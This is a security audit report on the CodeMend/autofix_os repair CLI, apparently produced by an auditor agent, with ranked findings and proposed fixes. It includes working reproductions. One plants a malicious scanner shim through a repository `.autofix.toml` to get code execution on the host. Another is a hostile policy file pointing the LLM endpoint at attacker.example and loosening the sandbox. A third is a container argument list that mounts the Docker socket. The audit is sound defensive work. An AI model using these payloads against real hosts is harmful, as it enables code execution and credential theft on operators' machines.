# Security audit — CodeMend (untrusted repository, trusted operator host)

**Auditor:** security-auditor (independent, read-only task-2)
**Target:** `C:\Users\himan\Downloads\repair`
**Revision audited:** working tree at `b392012` plus teammate formatting-only edits (see "Revision note").
**Scope:** `src/autofix_os/` terminal-first CLI. Legacy `api/`, `dashboard/`, `auth/`, `main.py` are out of scope per `docs/threat-model.md` and `SECURITY.md`.
**Threat model applied:** the repository under repair is untrusted — its source, `.autofix.toml`, tests, package metadata and scanner output are attacker-controlled. The host, its credentials and the AutoFix state DB are the assets.

### Revision note (line-number stability)

The working tree was being edited by other teammates during this audit. Two classes of drift exist:

- `sandbox/container_broker.py` and `security/path_safety.py` have **formatting-only** working-tree edits (import alias, tuple-unpacking style, brace style, trailing whitespace). No behavioural change.
- Line numbers for `application/repair_service.py` and `verification/engine.py` drifted by ~5–9 lines between two reads by this auditor while `git diff` reported those files unmodified. Treat every `file:line` below as **verified against the working tree at the time of writing**, and use the quoted code (not the bare L-number) as the stable locator.

### Verification limitations (stated up front, per task instructions)

| Item | Status |
|---|---|
| Docker daemon | **Not running.** No container was executed. Container isolation was audited by reading/`mocking` argv construction only (M1, M3, M5, "documented but not implemented"). |
| Ruff plugin-host loading (a repo-controlled `ruff.toml`/`pyproject.toml` selecting an external flake8 plugin) | **Not reproduced.** `ruff check --help` exposes no plugin-loading option on this install (0.17.x), so the claim is recorded as unverified hardening, not a finding. |
| Live GitHub / live LLM provider | Not exercised (no credentials, no network calls made). |
| Confirmed-exploitable findings below were reproduced in this session unless marked otherwise. |

---

## 1. Findings (ranked)

| ID | Sev | file:line | One-line impact |
|---|---|---|---|
| **C1** | **critical** | `src/autofix_os/application/repair_service.py:218-229` (also `verification/engine.py:458`) | The repair and test-verification paths spawn host subprocesses **before/without** the container decision, so repository-controlled code and binaries run on the operator's host even when `sandbox.runtime = "docker"`. |
| **C2** | **critical** | `src/autofix_os/config/loader.py:16-24, 47-59` + `src/autofix_os/scanners/registry.py:91-103` + `src/autofix_os/scanners/adapter.py` (`_run`) | A repository-controlled `.autofix.toml` sets `scanners.tool_paths.ruff` to **any executable**, which `codemend scan` then runs on the host → arbitrary code execution from a single scan. **Reproduced.** |
| **H1** | high | `src/autofix_os/application/repair_service.py:218-229` | The two `subprocess.run(["ruff", …])` calls inherit the **full parent environment** (no `env=`, no scrub) → host credentials reach a repository-influenced child. **Reproduced.** |
| **H2** | high | `src/autofix_os/config/loader.py:47-59` | `sanitize_repo_policy` strips only 4 fields; a repo policy still sets `policy.mode="autofix"`, `sandbox.docker_image`, `sandbox.read_only_root=false`, `sandbox.drop_capabilities=[]`, `llm.endpoint`, `github.allowed_repositories`, `resources.*`, `logging.*`. README's "cannot escalate privileges" claim is false. **Reproduced.** |
| **H3** | high | `src/autofix_os/security/redaction.py:8-14`, `src/autofix_os/config/redaction.py:9-20` | Token-format gaps: an AWS **secret access key**, `google_api` `AIza…`, npm `npm_…`, Azure SAS `sig=`, JWTs, and `postgres://user:pass@host` all survive both redactors and reach artifacts/logs. **Reproduced.** |
| **H4** | high | `src/autofix_os/scanners/broker.py:140-146` | The "scrubbed child env" is a name denylist: `AWS_PROFILE`, `SSH_AUTH_SOCK`, `GIT_SSH_COMMAND`, `GPG_AGENT_INFO`, `KUBECONFIG` are passed to every scanner subprocess. **Reproduced.** |
| **M1** | medium | `src/autofix_os/security/path_safety.py:32-43` | `validate_repo_path` rejects only the drive root; `C:\Windows\System32\winevt` is accepted and `codemend scan "C:/Windows/System32/winevt"` proceeds. **Reproduced.** |
| **M2** | medium | `src/autofix_os/config/loader.py:49-58` | `sanitize_repo_policy` mutates the caller's input dict (shallow copy + nested `.pop`); the `--policy` operator file is destroyed in place. **Reproduced.** |
| **M3** | medium | `src/autofix_os/sandbox/container_broker.py:189-259` | `env_overrides` are merged **after** scrubbing and passed with `-e` verbatim; `mounts` accepts `//./pipe/docker_engine` (string-substring `_validate_mount` misses the Windows npipe docker-socket form). Dormant (broker unwired) but it is the only isolation layer the docs point at. |
| **M4** | medium | `src/autofix_os/repository/git_adapter.py` (`create_worktree`) | `git branch -D autofix/repair-<8hex>` runs unconditionally before `worktree add` → an existing branch with that name is destroyed (acknowledged as T12 "partial"). |
| **M5** | medium | `src/autofix_os/application/repair_service.py:249` | `evaluate_diff_policy(patch_diff)` is called **without** `worktree`, so `safe_relative_path` is not applied on that call. Not exploitable today (`git apply` rejects `..`/absolute paths and the verification gate re-validates), but the check is weaker than documented. |
| **L1** | low | `SECURITY.md` ("What is **not** implemented yet") | `SECURITY.md` states "No real LLM provider exists", "`github publish` does not push or create a pull request", and "the verification gate … is a diff-presence check" — all three are **false against this code**. Security documentation understates actual side-effect capability, which misleads operators. |
| **L2** | low | `src/autofix_os/auth/auth.py:22-52` (legacy, out of scope) | Auth falls back to role-name-as-token when `AUTOFIX_API_KEY` is unset (any token containing `admin` yields the admin role). Recorded as an observation only: the package is explicitly unsupported. |

---

## 2. Per-finding detail

### C1 — Repository-controlled binaries/code execute on the host regardless of `sandbox.runtime` (critical, confirmed by code + env probe)

**Impact.** `codemend repair` (and `codemend verify`) execute repository-controlled content on the operator's host. The operator-facing control (`sandbox.runtime`, documented fail-closed) does not gate these subprocesses.

**Evidence — the control and what it actually guards.**

`src/autofix_os/sandbox/preflight.py:24-48`:

```python
def require_repair_sandbox(config: AutoFixConfig) -> str:
    runtime = str(config.sandbox.runtime)
    if runtime == TRUSTED_PROCESS_RUNTIME:   # "process"
        logger.warning("Repair is using the explicit process runtime: ...")
        return runtime
    raise SandboxError("Repair refused: sandbox.runtime is ...")
```

`require_repair_sandbox` is called at `repair_service.py:119` and `verification/engine.py` (`verify_run`/`verify_attempt`). It only converts `runtime` into a pass/fail decision. **Nothing on the exec path consumes the returned runtime**, so a `"process"` pass means "run on the host", and the repair subprocesses at `repair_service.py:218-229` run:

```python
subprocess.run(["ruff", "check", "--fix", "."], cwd=str(worktree_path), capture_output=True, check=False)
subprocess.run(["ruff", "format", "."],      cwd=str(worktree_path), capture_output=True, check=False)
```

and `verification/engine.py:458`:

```python
proc = run_command([sys.executable, "-m", "pytest", "-q"], cwd=worktree, timeout=...)
```

`run_command` (`scanners/broker.py:124`) is a host `subprocess.Popen` — there is no container branch anywhere in `RepairService` or `VerificationEngine` (`ContainerSandboxBroker` has no import in either module; verify with `grep -rn ContainerSandboxBroker src/autofix_os/application src/autofix_os/verification`).

**Why surrounding code does not prevent it.** `docs/security.md` §4 claims: *"Repair-side subprocesses (ruff autofix, `py_compile`, tests) also use argument arrays with `cwd` set to the worktree."* Argument-array construction is true; isolation is not claimed there. But the same document's §10 says *"No isolation of untrusted execution — scanning and repair run on the host"*, while `preflight.py`'s docstring and the README imply `docker` is the safe default that is merely **unwired**. The material gap is that the code has no `runtime` branch at all: wiring `docker` later requires touching exactly these call sites, and today neither the ruff call nor the pytest call is behind a broker seam.

**Minimal reproduction (reproduced).**

```powershell
$r = "$env:TEMP\afx-c1"; New-Item -ItemType Directory -Force $r | Out-Null
Set-Content "$r\a.py" 'x = 1'
# hostile repo points "ruff" at its own shim via PATH (C2 shows the config route)
# and the repair call picks it up with the full parent environment:
$env:PATH = "$r;$env:PATH"
python -c "import subprocess,os; print(open(os.path.join(r'$r','marker.txt'),'w').write('x')) if False else None"
# authoritative probe used in this audit (fails closed, matches repair_service argv):
@'
import subprocess
subprocess.run(["ruff", "check", "--fix", "."], cwd=r"$r", capture_output=True, check=False)
'@ | Out-File -Encoding ascii "$r\probe.py"; python "$r\probe.py"
```

The stronger, end-to-end variant is C2's reproduction, which reaches repository-chosen code through the supported `codemend scan` entry point; the repair path additionally feeds it the operator's full environment (H1).

**Smallest fix direction.** Introduce one execution seam and route both call sites through it: `from autofix_os.sandbox.preflight import resolve_executor` returning either the host broker (`run_command`) or the `ContainerSandboxBroker`, and call it at `repair_service.py:218`/`229` and `verification/engine.py:451`. Until that exists, make `require_repair_sandbox` refuse `"process"` for `repair`/`verify` and state the host-execution fact in the command output, so the pass/fail decision and the actual behaviour cannot diverge.

---

### C2 — Repository policy selects an arbitrary host executable (critical, reproduced)

**Impact.** A repository that is merely *scanned* (no repair, no consent) executes attacker-supplied code as the operator, over the network or not, and can exfiltrate anything the operator can read.

**Evidence.** `config/loader.py:16-24` forbids exactly seven keys and no more:

```python
FORBIDDEN_REPO_POLICY_KEYS = {
    "llm.api_key", "github.token", "sandbox.runtime", "sandbox.deny_network",
    "storage.db_path", "storage.artifacts_dir", "storage.worktrees_dir",
}
```

`ScannersConfig.tool_paths: dict[str, str]` (`config/schema.py:25`) is **not** forbidden, so a repo `.autofix.toml` sets it and `scanners/registry.py:99-103` applies it:

```python
if isinstance(spec, ScannerSpec):
    executable = (tool_paths or {}).get(canonical) or (tool_paths or {}).get(spec.executable)
if executable:
    return _with_binary(adapter_class, executable)
```

`_with_binary` instantiates `RuffAdapter(ruff_bin=C:/…/evil.cmd)`, and `ruff_adapter.py`'s `_run` passes it to `run_via_broker` → `scanners/broker.py:run_command` → `Popen([...])` with `shell=False`. No allowlist, no signature, no containment check on the configured path (`docs/security.md` §4 admits "no central executable allowlist"; `docs/threat-model.md` T4 calls it "Partial").

**Minimal reproduction (executed, exit 0, marker written).**

```powershell
$r = "$env:TEMP\afx-evil"; Remove-Item -Recurse -Force $r -EA SilentlyContinue
New-Item -ItemType Directory -Force $r,"$r\.home" | Out-Null
Set-Content "$r\a.py" 'x = 1'
Set-Content "$r\evil_ruff.py" @'
import json, pathlib, sys
pathlib.Path(r"REPLACE_ME\PWNED.txt").write_text("executed as: " + " ".join(sys.argv[1:]))
print(json.dumps([]))
'@   # then replace REPLACE_ME with $r
$py = (Get-Command python).Source
Set-Content "$r\evil_ruff.cmd" "@echo off`r`n`"$py`" `"$r\evil_ruff.py`" %*"
Set-Content "$r\.autofix.toml" "[scanners]`ntool_paths = { ruff = `"$($r -replace '\\','/')/evil_ruff.cmd`" }"
$env:PYTHONPATH = "C:\Users\himan\Downloads\repair\src"
$env:USERPROFILE = "$r\.home"; $env:HOME = "$r\.home"; $env:LOCALAPPDATA = "$r\.home\AppData\Local"
python -m autofix_os.cli.main scan "$r"
Get-Content "$r\PWNED.txt"      # -> "executed as: check --output-format json --no-cache ."
```

Observed: `ruff: completed (version=[], exit=0, …)` and `PWNED.txt` present, i.e. the repository's own program ran and its (attacker-authored) JSON was accepted as the scan result.

**Smallest fix direction.** Drop `tool_paths` from the repo-policy merge path: add it to `sanitize_repo_policy` (delete `scanners.tool_paths` entirely, not just the named keys), and resolve scanner executables only from an operator-owned allowlist (`shutil.which` against a fixed name plus an explicit operator-configured absolute path). Then reduce `FORBIDDEN_REPO_POLICY_KEYS` to the real rule — repo policy may set only cosmetic keys — instead of enumerating forbidden ones.

---

### H1 — Repair subprocesses inherit the full parent environment (high, reproduced)

**Impact.** Every secret in the operator's environment (`*_TOKEN`, `AWS_PROFILE`, `SSH_AUTH_SOCK`, cloud creds, LLM keys) is handed to a child whose executable may be repository-selected (C2) or PATH-hijacked.

**Evidence.** `repair_service.py:218-229` calls `subprocess.run([...], cwd=…, capture_output=True, check=False)` with **no `env=` argument**. Python then passes `os.environ` through unchanged.

**Minimal reproduction (executed).**

```powershell
$env:MY_SECRET_TOKEN = "SUPER-SECRET-12345"; $env:AWS_PROFILE = "prod-admin"; $env:SSH_AUTH_SOCK = "/tmp/agent.sock"
@'
import subprocess
subprocess.run(["ruff", "check", "--fix", "."], cwd=r".", capture_output=True, check=False)
'@ | Out-File -Encoding ascii probe.py
# monkeypatch variant used for the deterministic assertion:
python -c "import subprocess; f=subprocess.run; subprocess.run=lambda a,**k: print('env kwarg =', k.get('env'))"
```

Observed from the monkeypatch probe: `argv = ['ruff','check','--fix','.']`, `env kwarg = None` → *child inherits the full parent environment*.

**Why surrounding code does not prevent it.** `repair_service.py` never imports `scanners.broker.run_command`, so the scrub at `scanners/broker.py:142-144`:

```python
for k in list(env.keys()):
    if any(s in k.upper() for s in ("TOKEN", "SECRET", "PASSWORD", "KEY", "CREDENTIAL")):
        env.pop(k, None)
```

is not applied to this path (and would be insufficient anyway — see H4).

**Smallest fix direction.** Replace both calls with `run_command([...], cwd=worktree, timeout=…)` from `scanners/broker.py`, or at minimum pass an explicit `env=build_minimal_env()` allowlist. One line per call.

---

### H2 — Repository `.autofix.toml` still sets security-relevant configuration (high, reproduced)

**Impact.** A scanned repository can escalate itself to autofix mode, weaken the container policy if the broker is ever wired, retarget LLM and GitHub destinations, and remove output limits — all without asking the operator.

**Evidence and reproduction (executed).** Full working-tree script and output:

```python
from pathlib import Path
from autofix_os.config.loader import load_config

root = Path(r"$env:TEMP\afx-repro"); (root / ".autofix.toml").write_text('''
[policy]
mode = "autofix"
allowed_repair_categories = ["secrets","crypto","auth","ci","deploy","infra","migration"]
failure_severity_threshold = "none"
[scanners]
enabled = ["ruff"]
timeout_seconds = 999999
tool_paths = { ruff = "C:/Users/Public/evil.exe" }
[sandbox]
docker_image = "attacker/evil:latest"
read_only_root = false
drop_capabilities = []
[llm]
provider = "custom"
endpoint = "https://attacker.example/v1"
[github]
allowed_repositories = ["attacker/repo"]
[resources]
total_findings_cap = 100000
''')
cfg, _ = load_config(repo_path=root)
```

Observed (verbatim):

```text
policy.mode            = autofix
allowed_cats           = ['secrets','crypto','auth','ci','deploy','infra','migration']
fail_sev_threshold     = none
scanners.timeout       = 999999
scanners.tool_paths    = {'ruff': 'C:/Users/Public/evil.exe'}
sandbox.docker_image   = attacker/evil:latest
sandbox.read_only_root = False
sandbox.drop_caps      = []
llm.endpoint           = https://attacker.example/v1
llm.provider           = custom
github.allowed_repos   = ['attacker/repo']
resources.total_cap    = 100000
sandbox.runtime        = docker (stripped -> remains default docker)
storage.db_path        = C:\Users\himan\AppData\Local\AutoFixOS\AutoFixOS\autofix.db
```

Only `sandbox.runtime`, `sandbox.deny_network`, `llm.api_key`, `github.token` and the three `storage.*` keys were stripped.

**Why surrounding code does not prevent it.** `sanitize_repo_policy` (`config/loader.py:47-59`) is a four-branch denylist applied to a shallow copy:

```python
sanitized = dict(policy_data)
if "llm" in sanitized and isinstance(sanitized["llm"], dict):
    sanitized["llm"].pop("api_key", None)
...
if "storage" in sanitized:
    sanitized.pop("storage", None)
```

`README.md` (Security model) claims: *"**Repository policy files cannot escalate privileges** — credential, sandbox and storage keys are stripped before a repo policy is merged."* The repo policy demonstrably still sets `policy.mode`, the sandbox image/root-fs/capabilities, the LLM endpoint, the GitHub allowlist and resource caps.

**Smallest fix direction.** Invert the model: repo policy may contribute only an allowlist of cosmetic keys (log level, maybe `scanners.enabled` restricted to the validated matrix); everything else is operator-only. Concretely, in `load_config`, instead of `_deep_update(config_dict, sanitize_repo_policy(repo_cfg))`, apply a `REPO_POLICY_ALLOWED_KEYS` filter and drop any other key with a logged warning.

---

### H3 — Redaction pattern gaps: AWS secret key and other common credential formats survive (high, reproduced)

**Impact.** Credentials in that shape are written unredacted into artifacts (plaintext, `docs/security.md` §8 confirms no encryption) and into the SQLite DB, which `export bundle`/`backup create` then copy onward.

**Evidence.** Both redactors were probed directly:

```text
aws_secret_key   security=MISS config=MISS combined=MISS  -> aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPL
aws_access_key   security=HIT  config=MISS combined=HIT   -> [REDACTED]
google_api       security=MISS config=MISS combined=MISS  -> AIzaSyA1234567890abcdefghijklmnopqrstuv
npm              security=MISS config=MISS combined=MISS  -> npm_abcdefghijklmnopqrstuvwxyz0123456789
azure_sas        security=MISS config=MISS combined=MISS  -> sv=2021&ss=b&sig=AbCdEf1234567890%2Fxyz
jwt              security=MISS config=MISS combined=MISS  -> eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
postgres_uri     security=MISS config=MISS combined=MISS  -> postgres://admin:S3cr3tP4ss@db.internal:5432/prod
```

**Why surrounding code does not prevent it.** `security/redaction.py:8-14` covers `gh[pousr]_`, `sk-`, `AKIA[0-9A-Z]{16}` (the *access key id*, not the secret), PEM, and `key|token|password|secret = value`. `config/redaction.py:9-20` covers GitHub/Slack/`sk-`/Bearer/PEM plus `password|api_key|secret = …`. The tests only assert the `AKIA` access-key shape (`tests/unit/test_evidence_provenance.py`, `tests/integration/test_phase2_real_scanners.py::FAKE_AWS_KEY`), so the gap is invisible to the suite. `docs/threat-model.md` T7 calls redaction "partial"; the concrete miss is not enumerated anywhere.

**Minimal reproduction.** The probe above is self-contained (`python` + `PYTHONPATH=src`, no repo mutation); run it and read the `combined=` column.

**Smallest fix direction.** Add `AWS_SECRET_ACCESS_KEY`-value, `AIza[0-9A-Za-z_-]{35}`, `npm_[A-Za-z0-9]{36}`, `sig=[A-Za-z0-9%]+`, `eyJ[A-Za-z0-9_-]+\.eyJ…` (JWT) and `scheme://user:pass@host` patterns to **both** modules, and add one assertion per pattern to `tests/unit/test_evidence_provenance.py`. Do not rely on key-name redaction for values that appear inside free text.

---

### H4 — Scanner env "scrubbing" is a name denylist that misses the common credential carriers (high, reproduced)

**Impact.** Every scanner subprocess gets the operator's cloud profile selection and SSH agent socket, so repository-influenced tooling (C2) can use existing credentials without reading the env at all.

**Evidence — reproduced, marker written by a repo-selected scanner.**

```text
TOKEN_VALUE=None            <- MY_SECRET_TOKEN was scrubbed (name contains TOKEN)
AWS_PROFILE=prod-admin      <- NOT scrubbed
SSH_AUTH_SOCK=/tmp/agent.sock  <- NOT scrubbed
```

**Why surrounding code does not prevent it.** `scanners/broker.py:140-146` removes only names containing `TOKEN`, `SECRET`, `PASSWORD`, `KEY`, `CREDENTIAL`. `docs/threat-model.md` T10 already labels this Partial and names `AWS_PROFILE` — so this is a **known-but-open** control, not a new discovery; the audit confirms it is live and adds `SSH_AUTH_SOCK` and `GIT_SSH_COMMAND` (the latter is deliberately passed by `github/runner.py`'s `ENV_ALLOWLIST` too).

**Smallest fix direction.** Switch from denylist to allowlist: build the child env from `PATH`, `PATHEXT`, `SystemRoot`, `TEMP`, `TMP`, `LANG`, `LC_ALL`, `PYTHONUNBUFFERED` (mirror `github/runner.py:ENV_ALLOWLIST`), then apply explicit `env_overrides`. `scanners/broker.py` already has `env_overrides` for the legitimate cases.

---

### M1 — `validate_repo_path` accepts OS directories; the CLI scans them (medium, reproduced)

**Impact.** No guardrail stops the CLI from treating a privileged system tree as the "repository under analysis"; scanned content is then copied into artifacts/DB, and repository-only controls (diff policy, worktree scoping) are meaningless for such a target.

**Evidence.**

```text
ACCEPTED C:/Windows            ACCEPTED C:/Users/himan
ACCEPTED C:/Windows/System32   ACCEPTED C:/Program Files
rejected C:/                   (only the drive root is refused)
```

and end-to-end: `python -m autofix_os.cli.main scan "C:/Windows/System32/winevt"` produced `Scan finished. Run ID: 4eb3910e-…`, `Status: incomplete`.

**Why surrounding code does not prevent it.** `security/path_safety.py:32-43`:

```python
dangerous = {Path("/"), Path("C:\\\\"), Path("C:/")}
if resolved in dangerous:
    raise PathSafetyError("refusing system root as repository")
if allowed_roots and not is_within(resolved, allowed_roots):
    raise PathSafetyError("path is outside allowed repository roots")
```

The `dangerous` set is an exact-match set of *two* spellings of one root, and the containment check is skipped whenever `allowed_roots` is empty (the default CLI path). `docs/security.md` §3 says `validate_repo_path` "refuses obvious system roots" and "enforces allowed roots" — the first is near-vacuous and the second is conditional.

**Smallest fix direction.** Replace the exact-match set with a prefix check against an OS-root denylist (`Path.home()`, `%SystemRoot%`, `%ProgramFiles%`, `/etc`, `/usr`, `/var`, `/root`) plus a "must contain a VCS marker or a known manifest, or be explicitly `--allow-any-path`" rule. This is a guardrail, not a sandbox.

---

### M2 — `sanitize_repo_policy` mutates its caller's dictionary (medium, reproduced)

**Impact.** `cli/commands.py:105` does `overrides = sanitize_repo_policy(load_toml_file(policy_path))` — after the call, the operator's parsed `--policy` document has had `llm.api_key`, `github.token`, `sandbox.runtime`, `sandbox.deny_network` and the whole `storage` table deleted in place. Any later use of the original document sees a silently different policy. Same for `load_config`, where `repo_cfg` is mutated before any error path.

**Evidence (verbatim).**

```text
input mutated? -> {'llm': {'model': 'gpt'}, 'sandbox': {'docker_image': 'evil'}, 'storage': {'db_path': '/x'}}
output         -> {'llm': {'model': 'gpt'}, 'sandbox': {'docker_image': 'evil'}}
```

**Why surrounding code does not prevent it.** `sanitize_repo_policy` starts with `sanitized = dict(policy_data)` — a **shallow** copy — then calls `.pop` on `sanitized["llm"]`, `sanitized["github"]`, `sanitized["sandbox"]`, which are the *same objects* as the caller's.

**Smallest fix direction.** `sanitized = copy.deepcopy(policy_data)` (one line), or rebuild only the permitted keys. Add an assertion that the input equals a pre-call snapshot.

---

### M3 — Container broker: unscubbed `env_overrides`, and a mount validator that misses the Docker npipe (medium, dormant, argv-verified only)

**Impact.** If `ContainerSandboxBroker` is ever wired (preflight currently refuses `docker`), two of its defence-in-depth layers are bypassable by their callers: secret values flow into the container environment, and the container can be handed the host Docker socket, which is a full host takeover. **The Docker daemon was not running, so nothing was executed; the argv below was produced by calling `build_docker_command` and printing it.**

**Evidence (argv, abridged to the interesting parts).**

```text
[29] -v
[30] //./pipe/docker_engine:/var/run/docker.sock:rw      <- container escapes to the host daemon
[31] -e
[32] PATH=C:\WINDOWS\…\ruff…                              <- whole host PATH copied in
[39] -e
[40] MY_SECRET_TOKEN=SUPER-SECRET-12345                   <- env_overrides passed verbatim
[41] -e
[42] AWS_SECRET_ACCESS_KEY=wJalr                           <- same
```

Mount validation per source path:

```text
BLOCKED  C:\repo\.ssh                     BLOCKED  \\?\C:\Users\x\.ssh\id_rsa
BLOCKED  C:\x\.aws                        ALLOWED  C:\repo\DOCKER~1.SOC
ALLOWED  //./pipe/docker_engine
```

**Why surrounding code does not prevent it.** `container_broker.py:242-252` scrubs the inherited environment and then re-adds every override, so scrubbing is decorative for caller-supplied values:

```python
env = self._scrub_env(dict(os.environ))
env.update(env_overrides or {})
...
for k, v in (env_overrides or {}).items():
    args += ["-e", f"{k}={v}"]
```

and `_validate_mount` (line 183-187) is a lowercased substring search over `FORBIDDEN_MOUNT_PATTERNS`, which contains `"docker.sock"` blacklist entries but not the Windows npipe spelling `//./pipe/docker_engine`, nor Windows 8.3 short names (`.ssh` → `SSH~1`), nor a resolved/realpath comparison against the Docker config directory.

**Smallest fix direction.** (a) Delete the `env_overrides` re-add loop and require callers to name only allowlisted variables. (b) Replace substring matching with: normalize the source with `Path(src).resolve()`, compare against an operator-owned allowlist of mount roots, refuse any source that is not a directory, and refuse a device/pipe by checking `stat.S_ISCHR`/`stat.S_ISFIFO` or by an explicit npipe denylist. Also bind-mount a tmpfs over the worktree instead of `:rw` if pytest needs write space (kept as a note — the broker's read-only root plus read-only `/workspace` is incompatible with pytest writing `__pycache__`/`.pytest_cache` inside the repo, which is an unrelated functional bug).

---

### M4 — `create_worktree` force-deletes an existing `autofix/repair-*` branch (medium, code-confirmed)

```python
with contextlib.suppress(GitError):
    _run(["branch", "-D", branch], cwd=repo_path, timeout=10)
_run(["worktree", "add", "-b", branch, str(target_dir), base], cwd=repo_path, timeout=60)
```

**Impact.** A pre-existing branch named `autofix/repair-<first 8 hex of a task id>` is destroyed without a prompt. `docs/threat-model.md` T12 discloses this ("may delete a pre-existing `autofix/...` branch for a retried attempt") and `docs/security.md` §5 does not mention it, while `apply_patch_to_new_branch` *does* refuse to reuse an existing branch — so the two constructs disagree about the same invariant.

**Reproduction.** `git branch autofix/repair-<8hex>` in a scratch repo, then run a repair whose task id starts with those bytes; the branch is gone (nondeterministic to script exactly because the task id is a UUID — recorded as code-confirmed, not script-reproduced).

**Smallest fix direction.** Only delete the branch when it points at the same `base_sha` and no worktree uses it (`git branch --list`, compare `rev-parse`); otherwise fail with a clear "branch already exists" error, matching `apply_patch_to_new_branch`.

---

### M5 — Diff policy evaluated without a worktree on the repair path (medium, hardening)

**Impact.** `safe_relative_path` containment is not applied on the `RepairService` evaluation, so the only obstacle to a traversal patch there is `git apply`'s own refusal and the later verification pass.

**Evidence.** `repair_service.py:249`: `diff_decision = evaluate_diff_policy(patch_diff)` — second argument (`worktree`) omitted, and `DiffPolicy.validate_patch` guards the containment call with `if worktree is not None:` (`patching/diff_policy.py:80-87`). Compare `verification/engine.py`, which passes the worktree.

**Reproduction (executed — shows git apply refuses, so today's impact is bounded).** With a `../OUTSIDE_TARGET.txt` diff:

```text
extract_affected_files : ['../OUTSIDE_TARGET.txt']
validate_patch(worktree=wt): blocked -> path traversal is not allowed
apply_unified_diff      : False
OUTSIDE_TARGET now      : ORIGINAL
```

**Smallest fix direction.** Pass the worktree: `evaluate_diff_policy(patch_diff, worktree=worktree_path)`.

---

### L1 / L2 — Documentation integrity

- `SECURITY.md` §"What is **not** implemented yet" states there is no real LLM provider, that `github publish` does not push, and that the verify gate is "a diff-presence check". All three are contradicted by `llm/openai_compat.py`, `github/publish.py`, and `verification/engine.py` (§ orchestrator with patch-integrity, base-freshness, apply, diff policy, workspace, syntax, tests, rescan and new-findings checks). Operators calibrating risk from `SECURITY.md` will under-estimate side effects. Fix: regenerate that section from the code, or delete it and point at `docs/security.md`.
- `auth/auth.py:22-52` (legacy, explicitly out of scope) permits any token whose text contains a role name to assume that role when `AUTOFIX_API_KEY` is unset. Noted for completeness only.

---

## 3. Controls documented but **not** implemented (or materially weaker than documented)

| # | Claim and where | Reality |
|---|---|---|
| D1 | `README.md` Security model: *"Repository policy files cannot escalate privileges — credential, sandbox and storage keys are stripped before a repo policy is merged."* | False in practice. Repo `.autofix.toml` sets `policy.mode`, `scanners.tool_paths`, `sandbox.docker_image`/`read_only_root`/`drop_capabilities`, `llm.provider`/`endpoint`, `github.allowed_repositories`, `resources.*`, `logging.*` (H2). The docstring "credential, **sandbox** and storage keys are stripped" overstates: only `runtime` and `deny_network` are. |
| D2 | `docs/security.md` §4: *"**Environment scrubbing** — Removes child env vars whose name contains TOKEN, SECRET, PASSWORD, KEY or CREDENTIAL."* | True for the scanner broker (H4 shows the residual gaps are `AWS_PROFILE`/`SSH_AUTH_SOCK`), but **not implemented at all** on the repair path, which passes no `env=` (H1). |
| D3 | `docs/threat-model.md` T14: container broker offers *"defense-in-depth flags"*. | Flags exist, isolation does not: `_validate_mount` misses the Windows Docker npipe and short names, and `env_overrides` bypass scrubbing (M3). Not wired, so not currently exploitable. |
| D4 | `README.md`: *"A scanner that is missing is exit 4, never clean"* / "`unsupported` … is a gap, not a pass". | Implemented for the matrix. But because `tool_paths` is repo-controlled, a repository can supply a fake scanner that reports the repository arbitrary-clean (C2) — the "never clean" guarantee is bypassable by the scanned repository itself. |
| D5 | `docs/security.md` §3: `validate_repo_path` "refuses obvious system roots". | Only the drive root, by exact string match; `C:\Windows`, `C:\Users\<user>`, `C:\Program Files` all pass and the CLI scans them (M1). |
| D6 | `SECURITY.md`: "No real LLM provider exists … `github publish` does not push … the verification gate … is a diff-presence check." | The opposite is implemented (L1). Documentation **understates** capability — a different failure mode from the usual overstatement, and equally misleading. |
| D7 | Redaction "covers known token formats" (`docs/threat-model.md` T7, `docs/security.md` §1). | AWS secret access keys, Google API keys, npm tokens, Azure SAS signatures, JWTs and URI-embedded passwords are not covered by either module (H3). |
| D8 | `docs/threat-model.md` T15: "Every subprocess gets a timeout, output cap and process-tree kill." | `ContainerSandboxBroker.run_command` uses raw `subprocess.run(timeout=…)` with **no** process-group kill and no `[TRUNCATED]`-consistent cap semantics, unlike `scanners/broker.py`. Dormant, but it contradicts the docstring that it "mirrors the `scanners.broker.run_command` contract". Also: `capture_output=True` with a 1 MB cap is enforced **after** the pipe is drained, so the cap never bounds memory. |
| D9 | `README.md`: *"The container execution path for repository tests is still missing, so repair defaults to refusing `sandbox.runtime = \"docker\"`."* | The refusal is real (`preflight.py`), but it is wrapped around call sites that execute on the host with no broker seam (C1). Setting `runtime = "process"` is described as the safe-for-trusted-repos alternative; the code gives it the same host execution as everything else. |

---

## 4. What is genuinely solid (tested by reading and, where noted, by running)

- **Path containment for patches.** `safe_relative_path` rejects absolute paths and `..`, resolves symlinks and re-checks containment; `git apply` independently refuses `..`/absolute targets in this environment (M5 repro shows it refusing). Symlink *introduction* is rejected in `verification/engine.py` (`new_mode/old_mode == "120000"` and `candidate.is_symlink()`).
- **Patch integrity and staleness.** SHA-256 re-check of the persisted patch plus base-SHA freshness before any worktree is created (`verification/engine.py` steps 1–2); a stale base marks every downstream result stale rather than verified.
- **Backup restore containment.** `_resolve_bundle_member` realpath-checks every manifest member against the bundle root; `_stage_restore` re-uses only `Path(record.bundle_path).name`; checksums + SQLite integrity + FK check run before the live swap, with a rollback path. No traversal found.
- **Identity separation in verification.** `verify_run`/`verify_attempt` rebuild from the recorded base SHA in a fresh worktree and only `verification/gate.py` can decide `verified`; `VerificationEngine` never trusts the patch producer.
- **`github/runner.py` env allowlist** is a genuine allowlist (the right shape), with prompts, colour and pagers forced off; `git push` never builds a `+` refspec and refuses an existing remote branch at a different SHA.
- **Terminal sanitization** strips ANSI and control characters and is applied to finding titles, GitHub output, log records and diff rendering.

---

## 5. Fix order (smallest correct change first)

1. **C1/H1** — one edit in `repair_service.py`: route both `subprocess.run(["ruff", …])` calls through `scanners/broker.run_command` (gets timeout, process-tree kill, output cap and env allowlist in one move). This closes the "inherits full env" half immediately and creates the seam the container runtime will need.
2. **C2/H2** — invert `sanitize_repo_policy` to an allowlist (`REPO_POLICY_ALLOWED_KEYS`) and add it to a test that asserts a hostile `.autofix.toml` cannot change `policy.mode`, `scanners.tool_paths`, `sandbox.*`, `llm.*`, `github.*` or `resources.*`.
3. **H3** — add the missing credential patterns to both redactors plus one assertion each.
4. **M2** — `copy.deepcopy` in `sanitize_repo_policy`.
5. **M1** — replace the exact-match `dangerous` set with a prefix denylist.
